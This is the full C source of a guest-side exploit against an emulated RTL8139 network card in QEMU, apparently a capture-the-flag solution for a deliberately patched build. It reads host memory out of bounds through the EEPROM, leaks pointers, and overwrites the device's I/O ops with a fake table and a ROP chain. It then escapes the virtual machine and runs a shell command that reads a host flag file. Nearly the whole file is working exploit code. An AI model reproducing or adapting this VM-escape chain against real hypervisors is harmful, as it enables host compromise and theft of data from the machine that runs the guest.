// RTL8139 EEPROM OOB -> cplus_txbuffer arbitrary host write -> fake MemoryRegionOps -> stack pivot -> ROP execv
// Freestanding x86_64 guest payload.
typedef unsigned char u8; typedef unsigned short u16; typedef unsigned int u32; typedef unsigned long u64; typedef long i64;

static inline i64 sc(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f) {
    register i64 rax __asm__("rax") = n, rdi __asm__("rdi") = a, rsi __asm__("rsi") = b,
                 rdx __asm__("rdx") = c, r10 __asm__("r10") = d, r8 __asm__("r8") = e, r9 __asm__("r9") = f;
    __asm__ volatile("syscall" : "+a"(rax) : "D"(rdi), "S"(rsi), "d"(rdx), "r"(r10), "r"(r8), "r"(r9) : "rcx", "r11", "memory");
    return rax;
}
static void wr(const char *s, u64 n) { sc(1, 1, (i64)s, n, 0, 0, 0); }
static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static void puts_(const char *s) { wr(s, slen(s)); }
static void puthex(u64 v, int digits) {
    char b[24]; b[0] = '0'; b[1] = 'x';
    for (int i = 0; i < digits; i++) { int sh = (digits - 1 - i) * 4; int d = (v >> sh) & 0xf; b[2 + i] = d < 10 ? '0' + d : 'a' + d - 10; }
    b[2 + digits] = 0; wr(b, 2 + digits);
}
static void putdec(u64 v) { char b[24]; int i = 23; b[i] = 0; if (!v) b[--i] = '0'; while (v) { b[--i] = '0' + (v % 10); v /= 10; } wr(&b[i], 23 - i); }
static void put64(u64 v) { for (int i = 15; i >= 0; i--) { int d = (v >> (i * 4)) & 0xf; char c = d < 10 ? '0' + d : 'a' + d - 10; wr(&c, 1); } }
static void memzero(void *p, u64 n) { u8 *q = (u8 *)p; for (u64 i = 0; i < n; i++) q[i] = 0; }
static void memcpy_(void *d, const void *s, u64 n) { u8 *a = (u8 *)d; const u8 *b = (const u8 *)s; for (u64 i = 0; i < n; i++) a[i] = b[i]; }
void *memset(void *d, int c, u64 n) { u8 *a = (u8 *)d; for (u64 i = 0; i < n; i++) a[i] = (u8)c; return d; }
void *memcpy(void *d, const void *s, u64 n) { memcpy_(d, s, n); return d; }

static inline void outb(u16 p, u8 v) { __asm__ volatile("outb %0, %1" :: "a"(v), "Nd"(p)); }
static inline u8 inb(u16 p) { u8 v; __asm__ volatile("inb %1, %0" : "=a"(v) : "Nd"(p)); return v; }
static inline void outw(u16 p, u16 v) { __asm__ volatile("outw %0, %1" :: "a"(v), "Nd"(p)); }
static inline u16 inw(u16 p) { u16 v; __asm__ volatile("inw %1, %0" : "=a"(v) : "Nd"(p)); return v; }
static inline void outl(u16 p, u32 v) { __asm__ volatile("outl %0, %1" :: "a"(v), "Nd"(p)); }
static inline u32 inl(u16 p) { u32 v; __asm__ volatile("inl %1, %0" : "=a"(v) : "Nd"(p)); return v; }

static u32 pci_read32(u8 bus, u8 dev, u8 fn, u8 off) {
    outl(0xcf8, 0x80000000u | ((u32)bus << 16) | ((u32)dev << 11) | ((u32)fn << 8) | (off & 0xfc));
    return inl(0xcfc);
}
static void pci_write32(u8 bus, u8 dev, u8 fn, u8 off, u32 val) {
    outl(0xcf8, 0x80000000u | ((u32)bus << 16) | ((u32)dev << 11) | ((u32)fn << 8) | (off & 0xfc));
    outl(0xcfc, val);
}

#define REG_CFG9346 0x50
static u16 iob;
static void ee_wire(int cs, int sk, int di) { outb(iob + REG_CFG9346, (u8)(0x80 | (cs << 3) | (sk << 2) | (di << 1))); }
static int ee_clock(int di) { ee_wire(1, 0, di); ee_wire(1, 1, di); return inb(iob + REG_CFG9346) & 1; }
static void ee_begin(void) { ee_wire(0, 0, 0); ee_wire(1, 0, 0); }
static void ee_end(void) { ee_wire(0, 0, 0); outb(iob + REG_CFG9346, 0x00); }
static void ee_send_bits(u32 v, int n) { for (int i = n - 1; i >= 0; i--) ee_clock((v >> i) & 1); }
// Read 256 words starting at address 0 (uses patched auto-increment -> OOB words 64..255)
static void ee_read_all(u16 *words) {
    ee_begin();
    ee_clock(1);              // sync
    ee_send_bits(0x80 | 0, 8); // READ command, addr 0
    for (int i = 0; i < 256; i++) {
        u16 w = 0;
        for (int b = 0; b < 16; b++) w = (u16)((w << 1) | ee_clock(0));
        words[i] = w;
    }
    ee_end();
}
// Write n words starting at address 0, auto-incrementing (patched -> OOB words 64..)
static void ee_write_n(const u16 *words, int n) {
    u16 dummy[256]; (void)dummy;
    ee_begin();
    ee_clock(1);
    ee_send_bits(0x40 | 0, 8); // WRITE command, addr 0
    for (int i = 0; i < n; i++) {
        u16 v = words[i];
        for (int b = 15; b >= 0; b--) ee_clock((v >> b) & 1);
    }
    ee_end();
}

// guest page used for PCI DMA structures
static u8 *g_pg;
static u64 g_pa;
static u64 virt_to_phys(void *p) {
    i64 fd = sc(2, (i64)"/proc/self/pagemap", 0, 0, 0, 0, 0);
    if (fd < 0) { puts_("open pagemap fail\n"); return 0; }
    u64 va = (u64)p;
    u64 entry = 0;
    i64 r = sc(17, fd, (i64)&entry, 8, (i64)((va >> 12) * 8), 0, 0);
    sc(3, fd, 0, 0, 0, 0, 0);
    if (r != 8) { puts_("pread pagemap fail\n"); return 0; }
    puts_("pagemap entry="); put64(entry); puts_("\n");
    if (!(entry & (1ULL << 63))) { puts_("page not present\n"); return 0; }
    u64 pfn = entry & ((1ULL << 55) - 1);
    return (pfn << 12) | (va & 0xfff);
}

#define CP_TX_OWN (1u<<31)
#define CP_TX_EOR (1u<<30)
#define CP_TX_FS  (1u<<29)
#define CP_TX_LS  (1u<<28)

static void tx_ring_send(u32 dw0, u64 bufpa, u32 len) {
    u32 *d = (u32 *)g_pg; // descriptor 0 at page offset 0, descriptor 1 at offset 16
    d[0] = dw0 | (len & 0xffff);
    d[1] = 0;
    d[2] = (u32)bufpa;
    d[3] = (u32)(bufpa >> 32);
    for (int i = 4; i < 8; i++) d[i] = 0; // descriptor 1: host-owned -> loop stops
    outb(iob + 0x37, 0x04);           // ChipCmd = CmdTxEnb (resets currCPlusTxDesc=0)
    outl(iob + 0x20, (u32)g_pa);      // TxAddr[0] = ring phys low
    outl(iob + 0x24, (u32)(g_pa >> 32)); // TxAddr[1] = ring phys high
    outb(iob + 0xD9, 0x40);           // TxPoll: start C+ transmit
}

static u64 read_u64_words(const u16 *w, int idx) {
    u64 v = 0;
    for (int i = 0; i < 4; i++) v |= ((u64)w[idx + i]) << (16 * i);
    return v;
}

void _start(void) {
    puts_("\nEXP_BEGIN\n");
    long r = sc(172, 3, 0, 0, 0, 0, 0); // iopl(3)
    puts_("iopl="); putdec((u64)r); puts_("\n");

    // locate rtl8139 10ec:8139 on bus 0
    int dev_found = -1; u32 bar = 0;
    for (int dev = 0; dev < 32; dev++) {
        u32 vd = pci_read32(0, (u8)dev, 0, 0x00);
        if ((vd & 0xffff) == 0x10ec && ((vd >> 16) & 0xffff) == 0x8139) {
            dev_found = dev; bar = pci_read32(0, (u8)dev, 0, 0x10); break;
        }
    }
    puts_("rtl dev="); putdec((u64)dev_found); puts_(" bar0="); puthex(bar, 8); puts_("\n");
    if (dev_found < 0 || !(bar & 1)) { puts_("no rtl8139 io bar\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }
    iob = (u16)(bar & 0xfffc);
    // enable PCI I/O + Memory + Bus Master (bus_master_enable_region is disabled until BME set)
    u32 pcmd = pci_read32(0, (u8)dev_found, 0, 0x04);
    pci_write32(0, (u8)dev_found, 0, 0x04, pcmd | 0x7);
    puts_("pcicmd "); puthex(pcmd, 8); puts_(" -> "); puthex(pci_read32(0, (u8)dev_found, 0, 0x04), 8); puts_("\n");

    u8 mac[6]; for (int i = 0; i < 6; i++) mac[i] = inb(iob + i);
    puts_("mac="); for (int i = 0; i < 6; i++) { puthex(mac[i], 2); puts_(i < 5 ? ":" : "\n"); }

    // map one guest page and resolve its guest physical address
    g_pg = (u8 *)sc(9, 0, 0x1000, 3, 0x22, (i64)-1, 0);
    if ((i64)g_pg < 0) { puts_("mmap fail\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }
    memzero(g_pg, 0x1000);
    g_pa = virt_to_phys(g_pg);
    puts_("pg_va="); puthex((u64)g_pg, 16); puts_(" pg_pa="); puthex(g_pa, 16); puts_("\n");
    if (!g_pa) { puts_("pa fail\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }

    // ---- EEPROM dump #0 (before allocation) ----
    u16 w0[256]; ee_read_all(w0);
    puts_("w0[0..7]="); for (int i = 0; i < 8; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 ops(172..175)="); for (int i = 172; i < 176; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 owner(164..167)="); for (int i = 164; i < 168; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 opaque(176..179)="); for (int i = 176; i < 180; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");
    puts_("w0 txbuf(116..119)="); for (int i = 116; i < 120; i++) { puthex(w0[i], 4); puts_(" "); } puts_("\n");

    // ---- enable C+ TX, allocate cplus_txbuffer via first transmit descriptor ----
    outb(iob + 0x37, 0x04);   // ChipCmd: TxEnb
    outw(iob + 0xE0, 0x0001); // CpCmd: CPlusTxEnb
    memzero(g_pg + 0x100, 0x100);
    for (int i = 0; i < 0x40; i++) g_pg[0x100 + i] = (u8)(0x41 + (i & 15));
    tx_ring_send(CP_TX_OWN | CP_TX_FS, g_pa + 0x100, 0x40);
    puts_("alloc tx done; cpcmd="); puthex(inw(iob + 0xE0), 4);
    puts_(" chipcmd="); puthex(inb(iob + 0x37), 2);
    puts_(" txaddr0="); puthex(inl(iob + 0x20), 8);
    puts_(" txaddr1="); puthex(inl(iob + 0x24), 8);
    puts_(" desc0="); puthex(((u32 *)g_pg)[0], 8);
    puts_("\n");

    // ---- EEPROM dump #1: live pointers ----
    u16 w1[256]; ee_read_all(w1);
    u64 ops = read_u64_words(w1, 172);
    u64 owner = read_u64_words(w1, 164);
    u64 opaque0 = read_u64_words(w1, 176);
    u64 txbuf = read_u64_words(w1, 116);
    u64 tlen = (u64)(u32)((u32)w1[120] | ((u32)w1[121] << 16));
    u64 toff = (u64)(u32)((u32)w1[122] | ((u32)w1[123] << 16));
    u64 namep = read_u64_words(w1, 248);
    puts_("ops="); put64(ops); puts_("\nowner="); put64(owner); puts_("\nopaque0="); put64(opaque0); puts_("\ntxbuf="); put64(txbuf); puts_("\n");
    puts_("tlen="); putdec(tlen); puts_(" toff="); putdec(toff); puts_("\nname="); put64(namep); puts_("\n");

    const u64 OFF_RTL_OPS = 0x1a7b640;
    const u64 OFF_READ = 0x575c80;
    const u64 OFF_PIVOT = 0x64ce2c;
    const u64 OFF_POP_RDI = 0x44d2fd;
    const u64 OFF_POP_RSI = 0x47f1ce;
    const u64 OFF_EXECV_PLT = 0x34cc80;
    if ((ops & 0xfff) != 0x640) { puts_("bad ops leak\n"); }
    u64 pie = ops - OFF_RTL_OPS;
    puts_("pie="); put64(pie); puts_("\n");
    u64 state = owner;
    if (opaque0 != state) puts_("warn owner!=opaque0\n");
    if (!txbuf) { puts_("txbuf null\n"); sc(60, 1, 0, 0, 0, 0, 0); for(;;){} }

    // ---- build payload at g_pg+0x100: fake MemoryRegionOps + strings + argv + ROP ----
    u8 *pay = g_pg + 0x100;
    memzero(pay, 0x400);
    u64 *q = (u64 *)pay;
    q[0] = pie + OFF_READ;      // ops.read (unused)
    q[1] = pie + OFF_PIVOT;     // ops.write -> pivot gadget
    q[2] = 0; q[3] = 0;
    *(u32 *)(pay + 32) = 2;     // DEVICE_LITTLE_ENDIAN
    *(u32 *)(pay + 64) = 1;     // impl.min_access_size
    *(u32 *)(pay + 68) = 4;     // impl.max_access_size

    const char *s_path = "/bin/sh";
    const char *s_argc = "-c";
    const char *s_cmd = "echo PWNED_BY_QEMU; id; cat /flag 2>&1; for f in /proc/self/fd/*; do cat /flag >$f 2>/dev/null; done; echo FLAG_END";
    u64 path_ptr = txbuf + 0x60;
    u64 argc_ptr = txbuf + 0x70;
    u64 cmd_ptr = txbuf + 0x80;
    memcpy_(pay + 0x60, s_path, slen(s_path) + 1);
    memcpy_(pay + 0x70, s_argc, slen(s_argc) + 1);
    memcpy_(pay + 0x80, s_cmd, slen(s_cmd) + 1);
    u64 *argv = (u64 *)(pay + 0x180);
    argv[0] = path_ptr; argv[1] = argc_ptr; argv[2] = cmd_ptr; argv[3] = 0;

    u64 rop_ptr = txbuf + 0x200;
    u64 *rop = (u64 *)(pay + 0x200);
    rop[0] = pie + OFF_POP_RDI;
    rop[1] = path_ptr;
    rop[2] = pie + OFF_POP_RSI;
    rop[3] = txbuf + 0x180;
    rop[4] = pie + OFF_EXECV_PLT;
    rop[5] = 0;

    // stage payload into cplus_txbuffer offset 0 (FS resets offset)
    tx_ring_send(CP_TX_OWN | CP_TX_FS, g_pa + 0x100, 0x240);
    puts_("stage payload done\n");

    // ---- EEPROM write stream: set cplus_txbuffer = state+0x2cd0 (&bar_io.ops), len=0x10000, offset=0 ----
    u16 ww[124];
    for (int i = 0; i < 124; i++) ww[i] = w1[i];
    // EEPROM state-machine fields live in OOB words 64..73; keep state alive through the stream:
    ww[64] = 4;      // mode low16 = Chip9346_data_write
    ww[65] = 0;      // mode high16
    ww[66] = 0;      // tick low16
    ww[67] = 0;      // tick high16
    ww[68] = 0x0044; // address byte = 68, then ++ -> 69
    ww[69] = 0;      // input (self)
    ww[70] = 0;      // output
    ww[71] = 0x0101; // eecs=1, eesk=1, eedi=0, eedo=0
    ww[72] = 0;      // eedi/eedo/pad
    ww[73] = 0;      // pad
    u64 troot = state + 0x2cd0; // &s->bar_io.ops
    ww[116] = (u16)(troot & 0xffff);
    ww[117] = (u16)((troot >> 16) & 0xffff);
    ww[118] = (u16)((troot >> 32) & 0xffff);
    ww[119] = (u16)((troot >> 48) & 0xffff);
    ww[120] = 0; ww[121] = 1; // len = 0x10000
    ww[122] = 0; ww[123] = 0; // offset = 0
    puts_("eeprom write stream...\n");
    ee_write_n(ww, 124);
    puts_("eeprom write done\n");

    // ---- final TX: pci_dma_read writes [fake_ops, rop] to &bar_io.ops / &bar_io.opaque ----
    u64 *w16 = (u64 *)(g_pg + 0x800);
    w16[0] = txbuf;       // bar_io.ops
    w16[1] = rop_ptr;     // bar_io.opaque
    puts_("dma overwrite ops/opaque...\n");
    tx_ring_send(CP_TX_OWN | CP_TX_FS, g_pa + 0x800, 16);
    puts_("TRIGGER\n");
    // next port access dispatches through fake ops->write (pivot with rdi=opaque=rop_ptr)
    outl(iob + 0x00, 0);
    puts_("trigger returned?!\n");
    sc(60, 2, 0, 0, 0, 0, 0);
    for (;;) {}
}
